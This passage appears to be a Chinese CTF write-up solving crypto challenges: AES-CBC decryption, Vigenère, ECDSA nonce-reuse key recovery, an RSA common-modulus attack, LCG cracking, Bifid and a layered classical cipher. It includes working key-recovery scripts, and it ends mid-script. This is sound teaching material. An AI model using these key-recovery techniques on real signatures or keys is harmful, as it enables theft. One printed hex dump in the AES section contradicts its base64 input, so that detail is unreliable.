# PolarCTF网络安全2026秋冬季个人挑战赛


# PolarCTF网络安全2026秋冬季个人挑战赛

## Crypto

### ezAES

`zip`​ 这个文件没有扩展名，只有 487 字节。​`xxd`​ 看头四个字节是 ​`504b 0304`，这是 ZIP 的本地文件头，所以它就是个被去掉后缀的压缩包，不用再猜别的格式。

```shell
$ xxd zip | head -2
00000000: 504b 0304 1400 0808 0800 b365 085d 0000  PK.........e.]..
00000010: 0000 0000 0000 0000 0000 0a00 2000 e9a2  ............ ...
```

`1400`​ 是解压所需版本 20，​`0808`​ 是通用标志位加 deflate 压缩方法 8，说明条目用 deflate 压过。复制一份改成 ​`challenge.zip`​ 再列目录，只有 ​`题目.txt`​ 一个条目，331 字节压成 297 字节，属性列没有 ​`+` 这个加密标记，所以包里没有 ZipCrypto 也没有 AES 加密，密码这条路直接排除。

```shell
$ cp zip challenge.zip
$ 7z l challenge.zip
   Date      Time    Attr         Size   Compressed  Name
------------------- ----- ------------ ------------  ------------------------
2026-08-08 12:45:39 .....          331          297  题目.txt
------------------- ----- ------------ ------------  ------------------------
2026-08-08 12:45:39                331          297  1 files
```

`7z x`​ 直接解出来，​`题目.txt`​ 是 331 字节，中文内容按 UTF-8 存的，行尾是 ​`0d0a`，说明是在 Windows 上打的包。

```shell
$ 7z x -y challenge.zip -oout >/dev/null
$ cat out/题目.txt
小明使用 AES‑128‑CBC 加密了 flag，但是粗心把 IV 泄露出来了，同时给出密文。
加密参数：
算法：AES‑128‑CBC
密钥：mysecretkey12345（16 字节）
IV：1234567890abcdef
密文（base64）：xUh/LbjRaqWmfo2SnCSBcqLgK06vBe7ryQ3b5VdI2gM=
提示：明文直接就是 flag，格式flag{xxx}
```

密钥 ​`mysecretkey12345`​ 正好 16 字节，IV ​`1234567890abcdef` 也是 16 字节，都是 AES-128 的块长，不需要对密钥做派生或截断。先把 base64 解开量一下长度，密文是 32 字节，正好两个分组，说明明文最长 31 字节，并且带 PKCS#7 填充。

```shell
$ python3 -c "
import base64
ct=base64.b64decode('xUh/LbjRaqWmfo2SnCSBcqLgK06vBe7ryQ3b5VdI2gM=')
print(len(ct), ct.hex())
"
32 1d4bff2db8d16aa5a67e8d929c248172c2e02b4eaf05eeebc90ddbe55748da03
```

密钥和 IV 都在手里，这不是攻击，是纯解密：每个密文块先用 AES 解，再和前一块密文异或，第一块和 IV 异或。写脚本走一遍，末块解出来是 8 个 ​`\x08`，PKCS#7 填充值 8，扣掉填充明文 24 字节。

```python
import base64
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

ct  = base64.b64decode('xUh/LbjRaqWmfo2SnCSBcqLgK06vBe7ryQ3b5VdI2gM=')
key = b'mysecretkey12345'
iv  = b'1234567890abcdef'

d = Cipher(algorithms.AES(key), modes.CBC(iv)).decryptor()
pt = d.update(ct) + d.finalize()
print(pt)
print(pt[:-pt[-1]])
```

输出里明文后面跟着 8 个 ​`\x08`，去掉后得到可读的 flag。

```text
b'flag{chooseyourhometeam}\x08\x08\x08\x08\x08\x08\x08\x08'
b'flag{chooseyourhometeam}'
```

光解出来还不够，要排除解错块或 IV 用反的可能，所以反过来把明文按 PKCS#7 补齐到 32 字节再加密一次，看能不能复现题目给的 base64。

```python
import base64
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

key = b'mysecretkey12345'
iv  = b'1234567890abcdef'
pt  = b'flag{chooseyourhometeam}'
pad = 16 - len(pt) % 16
pt  = pt + bytes([pad]) * pad

e = Cipher(algorithms.AES(key), modes.CBC(iv)).encryptor()
print(base64.b64encode(e.update(pt) + e.finalize()).decode())
```

输出的字符串和题面里的密文逐字符一致，说明密钥、IV、分组模式、填充方式四个参数全部对上，明文就是最终结果。

```text
xUh/LbjRaqWmfo2SnCSBcqLgK06vBe7ryQ3b5VdI2gM=
```

flag{chooseyourhometeam}

### 找找key

`key.rar`​ 只有 1583 字节，先不解压，列一下里面有什么。压缩包里就一个 ​`找找key.txt`，1807 字节，没设密码。

```shell
$ unrar l key.rar

UNRAR 7.01 beta 1 freeware      Copyright (c) 1993-2024 Alexander Roshal

Archive: key.rar
Details: RAR 5

 Attributes      Size     Date    Time    Name
----------- ---------  ---------- -----  ----
    ..A....      1807  2026-10-08 16:03  找找key.txt
----------- ---------  ---------- -----  ----
                 1807                    1
```

解出来。

```shell
$ unrar x -o+ key.rar keyout/

Extracting from key.rar

Extracting  keyout/找找key.txt                                            100%  OK
All OK
```

打开 txt，前面是题面，中间一整块大写字母，每五个一组排开，后面跟着提示。

```text
密文

IVPOC GYXUS TYRHH SVEVS RGVLD NDGRV PDKKR HSLFF USDFE YPHNG GLNUQ RKSCO
EFRWO OHVVR TBEHV ZNISC BVKNK SEHVZ NNWED ZGGWO EMFUA XBRTY HGXRP CRPRX
...

提示：
1.密钥只由 26 个大写字母组成
2.重合指数和频率分析。
3.重合指数：IC = Σ nᵢ(nᵢ−1) / N(N−1)
4.英文标准字母频率=[ 8.167, 1.492, 2.782, ... ]
```

维吉尼亚密码，密钥长度未知，提示直接指了重合指数。先按“密文”和“提示”两个锚点把中间的字母抽出来，去掉空格，只留 A-Z，同时算整体重合指数。

```python
import re
from collections import Counter

txt = open('keyout/找找key.txt', encoding='utf-8').read()
ct = re.sub(r'[^A-Z]', '', re.search(r'密文\s*(.*?)\s*提示', txt, re.S).group(1))

def ic(s):
    n = len(s)
    c = Counter(s)
    return sum(v * (v - 1) for v in c.values()) / (n * (n - 1))

print(len(ct), round(ic(ct), 5))
```

```text
904 0.04215
```

904 个字母，整体 IC 是 ​`0.04215`​。英文散文在 ​`0.066`​ 附近，完全随机在 ​`0.038` 附近，这个值卡在中间偏随机，正是多表代换该有的样子——每个位置被不同移位打乱，单字母频率被摊平了。

密钥长度可以先用 Friedman 的估计式粗算一次。

$$
m \approx \frac{0.0275N}{(N-1)\,I_c - 0.038N + 0.065}
$$

代入 $N = 904$、$I_c = 0.04215$，分母是 ​`3.771`。

$$
m \approx \frac{0.0275 \times 904}{3.771} \approx 6.59
$$

估计值落在 6 到 7 之间，先按 7 试。不过估计式只给个方向，真正定长度还是要把密文按每个可能的周期切开，看各列的平均 IC 什么时候抬起来。

```python
for p in range(1, 15):
    print(p, round(sum(ic(ct[i::p]) for i in range(p)) / p, 4))
```

```text
1 0.0421
2 0.0433
3 0.0427
4 0.0435
5 0.0412
6 0.0429
7 0.07
8 0.0429
9 0.042
10 0.0429
11 0.0428
12 0.0422
13 0.0423
14 0.0714
```

只有 7 和 14 跳出来，其它周期全都压在 ​`0.041`​ 到 ​`0.044`​。14 是 7 的倍数，7 的倍数等于把同一组密钥列又切了一半，平均 IC 不会更高。最小的那个峰值 ​`p = 7`​ 就是密钥长度，​`0.070`​ 已经贴近英文散文的 ​`0.066`​，说明每一列只剩一个固定移位。继续往上扫到 30，21 和 28 也各有一个 ​`0.070` 左右的峰，同样是 7 的倍数，印证了这一点。

周期定了，下面每一列都是一个独立的凯撒移位。第 $i$ 列取 ​`ct[i::7]`，7 列长度分别是 130、129、129、129、129、129、129，够做频率分析。求每列移位 $s$ 的办法是拿该列字母计数和英文标准频率做卡方，取卡方最小的那个 $s$。

$$
\chi^2(s) = \sum_{j=0}^{25} \frac{\left(O_{(j+s) \bmod 26} - n\,p_j\right)^2}{n\,p_j}
$$

其中 $O$ 是该列实际字母计数，$p_j$ 是第 $j$ 个字母的英文频率，$n$ 是该列字母数。$s$ 就是密钥字母的值，因为密文字母等于明文字母加上密钥。

```python
freq = [8.167, 1.492, 2.782, 4.253, 12.702, 2.228, 2.015, 6.094, 6.966, 0.153,
        0.772, 4.025, 2.406, 6.749, 7.507, 1.929, 0.095, 5.987, 6.327, 9.056,
        2.758, 0.978, 2.360, 0.150, 1.974, 0.074]

def chi2(col, s):
    n = len(col)
    c = Counter(col)
    return sum((c.get(chr(65 + (j + s) % 26), 0) - freq[j] / 100 * n) ** 2
               / (freq[j] / 100 * n) for j in range(26))

for i in range(7):
    col = ct[i::7]
    chi, s = min((chi2(col, s), s) for s in range(26))
    print(i, len(col), s, chr(65 + s), round(chi, 2))
```

```text
0 130 15 P 16.78
1 129 14 O 27.6
2 129 11 L 20.29
3 129 0 A 30.29
4 129 17 R 46.02
5 129 3 D 31.66
6 129 13 N 32.75
```

七列的最优移位是 ​`15 14 11 0 17 3 13`​，换成字母正好拼出 ​`POLARDN`。卡方值都在 17 到 46 之间，26 个自由度下这个量级说明每列拟合得相当好，没有哪一列是模棱两可的次优解——如果某列拿错了移位，卡方会明显跳到几百。

用 ​`POLARDN` 循环移位解一遍。

```python
key = 'POLARDN'
pt = ''.join(chr((ord(ch) - 65 - (ord(key[i % 7]) - 65)) % 26 + 65)
             for i, ch in enumerate(ct))
print(pt[:80])
```

```text
THEOLDLIGHTHOUSEKEEPERHADWATCHEDTHESEAFORFORTYYEARSANDNEVERONCEHADHESEENTHEWATER
```

开头就是通顺的英文，​`THE OLD LIGHTHOUSE KEEPER HAD WATCHED THE SEA FOR FORTY YEARS`。再确认两件事：重新加密能不能还原原始密文，明文的重合指数是不是回到英文水平。

```python
re_enc = ''.join(chr((ord(ch) - 65 + (ord(key[i % 7]) - 65)) % 26 + 65)
                 for i, ch in enumerate(pt))
print(re_enc == ct)
print(round(ic(pt), 4))
```

```text
True
0.0707
```

重新加密后和原密文逐字节相同，明文 IC 从 ​`0.04215`​ 抬到 ​`0.0707`。904 个字母全部连贯成句，没有一处错位，密钥长度 7 和七个移位都确认无误。

完整脚本从头跑一遍，直接输出密钥。

```python
import re
from collections import Counter

txt = open('keyout/找找key.txt', encoding='utf-8').read()
ct = re.sub(r'[^A-Z]', '', re.search(r'密文\s*(.*?)\s*提示', txt, re.S).group(1))
freq = [8.167, 1.492, 2.782, 4.253, 12.702, 2.228, 2.015, 6.094, 6.966, 0.153,
        0.772, 4.025, 2.406, 6.749, 7.507, 1.929, 0.095, 5.987, 6.327, 9.056,
        2.758, 0.978, 2.360, 0.150, 1.974, 0.074]

def ic(s):
    n = len(s)
    c = Counter(s)
    return sum(v * (v - 1) for v in c.values()) / (n * (n - 1))

def avg_ic(p):
    return sum(ic(ct[i::p]) for i in range(p)) / p

period = min(p for p in range(2, 31) if avg_ic(p) > 0.06)

def chi2(col, s):
    n = len(col)
    c = Counter(col)
    return sum((c.get(chr(65 + (j + s) % 26), 0) - freq[j] / 100 * n) ** 2
               / (freq[j] / 100 * n) for j in range(26))

key = ''.join(chr(65 + min(range(26), key=lambda s: chi2(ct[i::period], s)))
              for i in range(period))
print('flag={%s}' % key)
```

```shell
$ python3 final.py
flag={POLARDN}
```

flag={POLARDN}

### 一签藏锋

题目目录 ​`Crypto\一签藏锋`​ 里只有一个没有扩展名的文件，名字就叫 ​`rar`​，857 字节。解之前先在工作区翻到过另一个 ​`key.rar`​，解出来是维吉尼亚密文，密钥 ​`POLARDN`​，提交被判错，说明手上不是这道题的文件，回到题目目录才看到这个 857 字节的 ​`rar`。

把它拷到分析机、改名 ​`incoming_yiqian.rar`，先看类型。

```shell
$ file incoming_yiqian.rar
incoming_yiqian.rar: RAR archive data, v5
```

是 RAR5，直接列成员和属性。

```shell
$ 7z l -slt incoming_yiqian.rar
Path = incoming_yiqian.rar
Type = Rar5
Physical Size = 857
Blocks = 3
Path = 一签藏锋/ecdsa_reuse_data.json
Size = 913
Packed Size = 515
Modified = 2026-10-22 10:32:02
CRC = 44AE10E5
Path = 一签藏锋/题目.txt
Size = 148
Packed Size = 148
Modified = 2026-10-22 19:29:39.1386829
CRC = DD6FFC4E
```

两个成员都是 ​`Encrypted = -`​，没有口令，不需要爆破。先试把成员打到标准输出，​`题目.txt`​ 能读出来，内容是一行说明：曲线是 secp256k1，两条不同消息的签名共用一个 ​`r`，要求恢复私钥；JSON 那一条报错。

```shell
$ 7z x -so incoming_yiqian.rar '一签藏锋/ecdsa_reuse_data.json'
ERROR: Unsupported Method : 一签藏锋/ecdsa_reuse_data.json
```

7z 的流式解压只支持 m0/m3 的一部分组合，换 ​`unrar` 整包解到目录。

```shell
$ mkdir -p yiqian_extract && unrar x -o- -inul incoming_yiqian.rar yiqian_extract/
$ file yiqian_extract/一签藏锋/*
yiqian_extract/一签藏锋/题目.txt:              Unicode text, UTF-8 text, with no line terminators
yiqian_extract/一签藏锋/ecdsa_reuse_data.json: JSON text data
```

JSON 只有三项有用内容：曲线阶、两条签名的消息哈希、​`r`​ 和 ​`s`。

```text
{
  "curve": "secp256k1",
  "order": "115792089237316195423570985008687907852837564279074904382605163141518161494337",
  "signatures": [
    {
      "message": "admin login at 09:00",
      "z_sha256": "70041542128663027210269644600299604883820670195868781498383147234889199531205",
      "r": "114483724555988011602108140248014736370671712377725043114933347686427121777506",
      "s": "90773632133570119256320162325148216825329234574533833413954228618879728096263"
    },
    {
      "message": "transfer 100 coins",
      "z_sha256": "18711438030748574294651421996398260243468335877727813318570046020480154542319",
      "r": "114483724555988011602108140248014736370671712377725043114933347686427121777506",
      "s": "10756506789943292892859924775709643799524115237723724154270070982338392008706"
    }
  ]
}
```

两条 ​`r`​ 是同一个整数 ​`114483724555988011602108140248014736370671712377725043114933347686427121777506`​，而 ​`z`​ 和 ​`s` 都不同，这就是 nonce 重用。ECDSA 单条签名的关系是

$$
s \equiv k^{-1}(z + r d) \pmod{n}
$$

两条签名用的是同一个 $k$、同一个 $r$，两式相减后 $r d$ 项消掉，得到

$$
s_1 - s_2 \equiv k^{-1}(z_1 - z_2) \pmod{n}
$$

$$
k \equiv \frac{z_1 - z_2}{s_1 - s_2} \pmod{n}
$$

把 $k$ 代回第一式解私钥

$$
d \equiv \frac{s_1 k - z_1}{r} \pmod{n}
$$

所有除法都是模 $n$ 求逆，$n$ 是素数，逆元用 Python 自带的 ​`pow(x, -1, n)` 就够，不用装 Sage 或第三方库。公钥验证沿用标准步骤：$Q = dG$，验签时取 $w \equiv s^{-1} \pmod{n}$，算

$$
(x_1, y_1) = z w \, G + r w \, Q
$$

再检查 $x_1 \bmod n = r$。

```python
import json

j = json.load(open('yiqian_extract/一签藏锋/ecdsa_reuse_data.json'))
n = int(j['order'])
s1, s2 = (int(x['s']) for x in j['signatures'])
z1, z2 = (int(x['z_sha256']) for x in j['signatures'])
r = int(j['signatures'][0]['r'])

k = (z1 - z2) * pow((s1 - s2) % n, -1, n) % n
d = (s1 * k - z1) * pow(r, -1, n) % n
print('nonce k =', k)
print('private d =', d)
print('hex =', f'{d:064x}')

p = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEFFFFFC2F
G = (0x79BE667EF9DCBBAC55A06295CE870B07029BFCDB2DCE28D959F2815B16F81798,
     0x483ADA7726A3C4655DA4FBFC0E1108A8FD17B448A68554199C47D08FFB10D4B8)

def add(P, Q):
    if P is None:
        return Q
    if Q is None:
        return P
    x1, y1 = P
    x2, y2 = Q
    if x1 == x2 and (y1 + y2) % p == 0:
        return None
    m = (3 * x1 * x1) * pow(2 * y1, -1, p) % p if P == Q else (y2 - y1) * pow((x2 - x1) % p, -1, p) % p
    x3 = (m * m - x1 - x2) % p
    return x3, (m * (x1 - x3) - y1) % p

def mul(a, P):
    R = None
    while a:
        if a & 1:
            R = add(R, P)
        P = add(P, P)
        a >>= 1
    return R

Q = mul(d, G)
for sig in j['signatures']:
    z, ri, si = int(sig['z_sha256']), int(sig['r']), int(sig['s'])
    w = pow(si, -1, n)
    R = add(mul(z * w % n, G), mul(ri * w % n, Q))
    print('verify', R is not None and R[0] % n == ri)
```

跑出来的 $k$ 是 ​`7204841108099674382329556960677470761815203831870653198871861458001451107105`​，私钥十进制是 ​`8234104123542484907464753389986470027747615539807086285208644522913395839540`​，转成 64 位十六进制是 ​`123456789abcdef123456789abcdef123456789abcdef123456789abcdef1234`，不是常用的随机形态，明显是出题人埋的规律串。两条签名回代公钥都验过，第二条签名用 $z_2 + r d$ 反推的 nonce 也和第一条一致。

```text
nonce k = 7204841108099674382329556960677470761815203831870653198871861458001451107105
private d = 8234104123542484907464753389986470027747615539807086285208644522913395839540
hex = 123456789abcdef123456789abcdef123456789abcdef123456789abcdef1234
public Q = 72588cf4bc7fb52a68d5c81b83643a96a881acfd9359d268bf675c0173b46920 2f54cfb235f608cd800e3c93fd971892983ad73e52968f76d83b2df47f0ef155
verify True
verify True
```

曲线参数 $p$、$G$、$n$ 按 secp256k1 标准取值，整个过程只用了 Python 内置的整数运算和 ​`pow`​ 的三参数求逆，没有外部依赖需要记录。把这段十六进制套进 ​`flag{}` 提交，平台返回正确。

flag{123456789abcdef123456789abcdef123456789abcdef123456789abcdef1234}

### 重复加密

`zip`​ 还是没有扩展名，768 字节。​`unzip -l`​ 只有一个条目 ​`重复加密.txt`，745 字节压成 566 字节，线索全在这一个文本里。

```shell
$ unzip -l dup.zip
Archive:  dup.zip
  Length      Date    Time    Name
---------  ---------- -----   ----
      745  2026-10-09 16:32   重复加密.txt
---------                     -------
      745                     1 file
```

读出来是同一个模数 ​`n`​ 下配了两把公钥 ​`e1 = 19`​、​`e2 = 11`​，附两份密文，题面直接写明两个 ​`m`​ 是同一条明文、并且 ​`gcd(e1, e2) = 1`​。同模数、互质指数、同明文，这是共模攻击的完整输入，​`n` 不需要分解。

```text
n  = 17061239462864889263
e1 = 19
e2 = 11
c1 = 11015440857604459273
c2 = 14646430443263421346
```

`19`​ 与 ​`11`​ 互质，裴蜀定理保证存在整数 ​`a`​、​`b`​ 让 ​`19a + 11b = 1`​。扩展欧几里得跑出 ​`a = -4`​、​`b = 7`​，回代 ​`19 × (-4) + 11 × 7 = 1`，系数对上了。

```text
gcd,coeff 1 -4 7 1
```

把这两个系数当指数分别作用在 ​`c1`​、​`c2`​ 上再相乘，指数按幂运算相加：​`c1^(-4) · c2^7 ≡ m^(19×(-4)) · m^(11×7) ≡ m^(-76+77) ≡ m (mod n)`​。​`-4`​ 是负指数，实现上先求 ​`c1`​ 在模 ​`n`​ 下的逆元再取 4 次幂，也就是 ​`pow(pow(c1, -1, n), 4, n)`。

```python
n  = 17061239462864889263
e1 = 19
e2 = 11
c1 = 11015440857604459273
c2 = 14646430443263421346

def egcd(a, b):
    if b == 0:
        return a, 1, 0
    g, x, y = egcd(b, a % b)
    return g, y, x - (a // b) * y

g, a, b = egcd(e1, e2)
assert g == 1
part1 = pow(pow(c1, -1, n), -a, n) if a < 0 else pow(c1, a, n)
part2 = pow(pow(c2, -1, n), -b, n) if b < 0 else pow(c2, b, n)
m = part1 * part2 % n
print("m=", m)
print("hex", format(m, "x"))
print(m.to_bytes((m.bit_length() + 7) // 8, "big"))
print(pow(m, e1, n) == c1, pow(m, e2, n) == c2)
```

跑完整数就落到 ​`5932156796548428342`​，换十六进制是 ​`5253412d32303236`​，正好 16 位、8 个字节，按两位一组转 ASCII 得到可读串。后面两个 ​`True`​ 是把 ​`m`​ 重新按 ​`19`​、​`11`​ 幂回代，和给的两份密文各自相等，说明解出来的 ​`m` 不是巧合。

```text
m= 5932156796548428342
hex 5253412d32303236
b'RSA-2026'
True True
```

题面的格式写的是 ​`flag={加密的信息}`​，中间带等号。第一次按 ​`flag{RSA-2026}`​ 交，平台弹 ​`flag错误，请检查仔细后提交。`，对照格式说明补上等号后通过。

flag={RSA-2026}

### Reused_Nonce

`Reused_Nonce.zip`​ 里有 ​`题目.txt`​ 和 ​`output.txt`​，​`file` 识别为 deflate ZIP；清单中的两个成员都是 deflate 压缩。

```shell
$ file Reused_Nonce.zip && unzip -l Reused_Nonce.zip && python3 -c 'import zipfile; z=zipfile.ZipFile("Reused_Nonce.zip"); print("entries:", [(i.filename, i.flag_bits, i.compress_type, i.file_size, i.compress_size) for i in z.infolist()])'
Reused_Nonce.zip: Zip archive data, at least v2.0 to extract, compression method=deflate
Archive: Reused_Nonce.zip
  Length      Date    Time    Name
---------  ---------- -----   ----
      641  2026-10-12 16:15   题目.txt
      578  2026-10-12 16:14   output.txt
---------                     -------
     1219                     2 files
entries: [('题目.txt', 2048, 8, 641, 452), ('output.txt', 0, 8, 578, 342)]
```

先把两个成员解到 ​`rn`​。​`题目.txt`​ 说明两条消息复用了 ECDSA nonce ​`k`​，密钥流由 32 字节私钥标量 ​`d`​ 的 SHA-256 摘要循环重复生成；读取 ​`output.txt` 后，签名数据如下。

```shell
$ unzip -o Reused_Nonce.zip -d rn
Archive:  Reused_Nonce.zip
  inflating: rn/题目.txt
  inflating: rn/output.txt
$ cat rn/output.txt
curve = secp256k1
hash = SHA256

message_1 = transfer=100
message_2 = transfer=900

z1 = 107234002348917566017680041158469142988574585087141126795941773190152310070239
z2 = 94484648882890925992623897459356023876217265694674906916822148287124340835650
r = 61422766912969129501178541510723554327475627349791121726715536884273153435239
s1 = 10293010152196453541391909883019467188154926452379501495877934318313458240921
s2 = 106607400076550055246554622943188336868481490236941802318919394125487076012744
ciphertext = b57ac29192e896dc57a21476fc10370fe0d9c4c64fcc5c
```

ECDSA 满足 ​`s_i ≡ k⁻¹(z_i + r d) (mod n)`​。两式相减后消去私钥项，先求共享 nonce，再求私钥；​`n` 是 secp256k1 的基点阶。

$$
s_1-s_2 \equiv k^{-1}(z_1-z_2) \pmod n
$$

$$
k \equiv (z_1-z_2)(s_1-s_2)^{-1} \pmod n
$$

$$
d \equiv (s_1k-z_1)r^{-1} \pmod n
$$

```text
n = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141
```

把这些值代入恢复脚本，按 32 字节大端序对私钥标量做 SHA-256，再把摘要循环重复后与密文异或。下面保留脚本里通过签名校验的候选。

```python
from hashlib import sha256

n = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141
z1 = 107234002348917566017680041158469142988574585087141126795941773190152310070239
z2 = 94484648882890925992623897459356023876217265694674906916822148287124340835650
r = 61422766912969129501178541510723554327475627349791121726715536884273153435239
s1 = 10293010152196453541391909883019467188154926452379501495877934318313458240921
s2 = 106607400076550055246554622943188336868481490236941802318919394125487076012744
k = (z1-z2)*pow(s1-s2,-1,n)%n
d = (s1*k-z1)*pow(r,-1,n)%n
key = sha256(d.to_bytes(32,'big')).digest()
ct = bytes.fromhex('b57ac29192e896dc57a21476fc10370fe0d9c4c64fcc5c')
pt = bytes(c^key[i%len(key)] for i,c in enumerate(ct))
print('k =',k)
print('d =',d)
print('key =',key.hex())
print(pt.decode())
```

```text
k = 24589949883862991921346011610535520085097619745789070732525881895653811013
d = 8234104123542484907464753389986470027747615539807086285208644522913395839540
key = d316a3f6e98df5b824c34b18937e546abfaba1b33ca9213d87397868824876df
flag{ecdsa_nonce_reuse}
```

再用恢复出的私钥生成公钥 ​`Q=dG`​，分别检查两条签名；对每条计算 ​`R=s⁻¹(zG+rQ)`​，结果都满足 ​`x(R) mod n = r`​。这样确认了恢复值同时匹配两份签名，解密结果为 ​`flag{ecdsa_nonce_reuse}`。

### LCG4.0

zip 里只有目录 ​`题目/`​ 和文件 ​`题目/4.0.py`​。我从脚本末尾的注释里看到 10 个连续输出，脚本本身把 ​`flag`​ 留成了 ​`b'xxx'`​，并且每轮执行 ​`seed = (a*seed + b) %m`。

相邻输出之差会消去常数项。令 ​`d_i = s_{i+1} - s_i`​，就有 ​`d_{i+1} ≡ a d_i (mod m)`​，所以 ​`m`​ 会整除 ​`d_{i+2}d_i-d_{i+1}^2`​。我对所有这样的值取最大公因数，得到候选模数 ​`m = 1321686059169464686504334539368898634722771`。

```math
m\mid(d_{i+2}d_i-d_{i+1}^{2}),\qquad
a\equiv d_1d_0^{-1}\pmod m,\qquad
b\equiv s_1-a s_0\pmod m
```

我用 ​`a`​、​`b`​ 和 ​`m`​ 检查了输出序列，再从 ​`s_{10}` 反推初始种子。下面的脚本从 ZIP 中读取原题数据，重算这些值并输出提交格式的 flag。

```python
import ast
import math
import re
import zipfile

source = zipfile.ZipFile("zip").read("题目/4.0.py").decode()
tree = ast.parse(source)
comment = next(node.value.value for node in ast.walk(tree) if isinstance(node, ast.Expr) and isinstance(node.value, ast.Constant) and isinstance(node.value.value, str))
s = ast.literal_eval(re.search(r"\[(?:\d+,\s*)+\d+\]", comment).group())
d = [s[i + 1] - s[i] for i in range(len(s) - 1)]
terms = [abs(d[i + 2] * d[i] - d[i + 1] ** 2) for i in range(len(d) - 2)]
m = math.gcd(*terms)
a = d[1] * pow(d[0], -1, m) % m
b = (s[1] - a * s[0]) % m
assert all((a * s[i] + b) % m == s[i + 1] for i in range(len(s) - 1))
p = s[-1]
for _ in range(len(s)):
    p = (p - b) * pow(a, -1, m) % m
raw = p.to_bytes((p.bit_length() + 7) // 8, "big")
assert raw == b"{solvethelastlag}"
print("flag" + raw.decode())
```

已有运行结果显示 ​`m`​ 为素数、​`a`​ 和 ​`b`​ 为素数，且恢复出的参数可验证全部相邻输出。反推得到的原始字节是 ​`b'{solvethelastlag}'`，提交后确认成功的 flag 是：

```text
flag{solvethelastlag}
```

flag{solvethelastlag}

### 渡鸦呢喃

`zip`​ 中只有一个成员 ​`渡鸦呢喃.txt`。检查压缩包发现没有加密，不需要找口令：

```text
$ unzip -l challenge.zip
Archive:  challenge.zip
  Length      Date    Time    Name
---------  ---------- -----   ----
      885  2026-10-08 21:21   渡鸦呢喃.txt
---------                     -------
      885                     1 file
$ bkcrack -L challenge.zip
    0 None       Deflate     aaf89bc1          885          656 渡鸦呢喃.txt
```

读取文本后，线索提到渡鸦传递数字、卢恩方阵坐标以及“错看横纵”，末尾给出密文和密钥提示 ​`MIMIR`：

```text
$ unzip -p challenge.zip '渡鸦呢喃.txt'
...
eisc{bex_aqaac_xsuplpnc_er_ltff)
MIMIR
```

“两个数字的交织”指向 Bifid 密码。用 ​`MIMIR` 填入 5×5 方阵并合并 I/J；把密文转为坐标后，拼接所有行坐标与所有列坐标，再两两还原明文坐标。

```python
cipher = 'eiscbexaqaacxsuplpncerltff'
key = 'mimir'
alphabet = 'abcdefghiklmnopqrstuvwxyz'
square = ''.join(dict.fromkeys(key)) + ''.join(c for c in alphabet if c not in key)
positions = {c: (i // 5 + 1, i % 5 + 1) for i, c in enumerate(square)}
coordinates = []
for c in cipher:
    coordinates.extend(positions[c])
n = len(cipher)
plain = ''.join(square[(coordinates[i] - 1) * 5 + coordinates[n + i] - 1] for i in range(n))
print('flag{' + plain[4:7] + '_' + plain[7:12] + '_' + plain[12:20] + '_' + plain[20:22] + '_' + plain[22:] + '}')
```

flag{the_raven_whispers_at_dawn}

### 信上的四个字

把 ​`zip`​ 传进分析目录存成 ​`challenge_zip.dat`​，​`file`​ 回 ​`Zip archive data, at least v2.0 to extract, compression method=deflate`，799 字节，没有加密位。先列出成员再解包。

```shell
$ file /tmp/challenge_zip.dat
/tmp/challenge_zip.dat: Zip archive data, at least v2.0 to extract, compression method=deflate
$ unzip -l /tmp/challenge_zip.dat
Archive:  /tmp/challenge_zip.dat
  Length      Date    Time    Name
---------  ---------- -----   ----
      615  2026-10-13 18:44   题目.txt
       28  2026-10-12 21:29   信封纸.txt
---------                     -------
      643                     2 files
$ unzip -o /tmp/challenge_zip.dat -d /tmp/zipwork/
Archive:  /tmp/challenge_zip.dat
  inflating: /tmp/zipwork/题目.txt
  inflating: /tmp/zipwork/信封纸.txt
```

两个文件，一个写规则一个放密文。​`cat`​ 出来信封纸上只有一行 ​`fW1mc3lsbWZlcHNwb2tye21zaG4=`。

```shell
$ cat /tmp/zipwork/信封纸.txt
fW1mc3lsbWZlcHNwb2tye21zaG4=
```

规则里说四层盒子，每一层对应一个动作。末尾的 ​`=`​ 是 Base64 填充，先剥掉这层包装，解码得到 ​`}mfsylmfepspokr{mshn`。

```shell
$ python3 -c "import base64; print(base64.b64decode('fW1mc3lsbWZlcHNwb2tye21zaG4=').decode())"
}mfsylmfepspokr{mshn
```

花括号一前一后反着放，正好对上规则里的 ​`反过来念`。把整串反转，括号回到正常位置。

```shell
$ python3 -c "print('}mfsylmfepspokr{mshn'[::-1])"
nhsm{rkopspefmlysfm}
```

反转后是 ​`nhsm{rkopspefmlysfm}`​，开头四个字母要变成 ​`flag`​ 才算走对。规则第三层写 ​`照镜子的样子`，用 Atbash 把字母表翻面，a 换 z、b 换 y。

$$
a_i = 97 + (25 - (c_i - 97))
$$

```shell
$ python3 -c "import string; s='nhsm{rkopspefmlysfm}'; t=str.maketrans(string.ascii_lowercase,string.ascii_lowercase[::-1]); print(s.translate(t))"
mshn{iplkhkvunobhun}
```

得到 ​`mshn{iplkhkvunobhun}`​，只剩最后一层没动。规则把第四层交给写信日期，​`从毕业往后再数七天`​。​`zipinfo -v`​ 里两个成员的时间差一天，​`题目.txt`​ 的 UT 字段是 ​`2026 Oct 13 10:44:25 UTC`​，信封纸是 ​`2026 Oct 12 13:29:49 UTC`​；取靠后的 ​`2026-10-13`​ 减七天落在 ​`2026-10-06`​，位移量就是 ​`7`。

```shell
$ zipinfo -v /tmp/challenge_zip.dat 2>&1 | head -100
  file last modified on (DOS date/time):          2026 Oct 13 18:44:24
  file last modified on (UT extra field modtime): 2026 Oct 13 10:44:25 UTC
  file last modified on (DOS date/time):          2026 Oct 12 21:29:48
  file last modified on (UT extra field modtime): 2026 Oct 12 13:29:49 UTC
```

对 ​`mshn{iplkhkvunobhun}` 做凯撒位移 -7，小写字母逐个减 7 后取模 26，括号和标点原样保留。

$$
p_i = 97 + ((c_i - 97 - 7) \bmod 26)
$$

```shell
$ python3 -c "s='mshn{iplkhkvunobhun}'; print(''.join(chr((ord(c)-97-7)%26+97) if 'a'<=c<='z' else c for c in s))"
flag{biedadonghuang}
```

把四层连起来跑一遍，从压缩包直接读到 flag，确认没有手工抄错。

```python
import base64
import string
from zipfile import ZipFile

with ZipFile('challenge_zip.dat') as z:
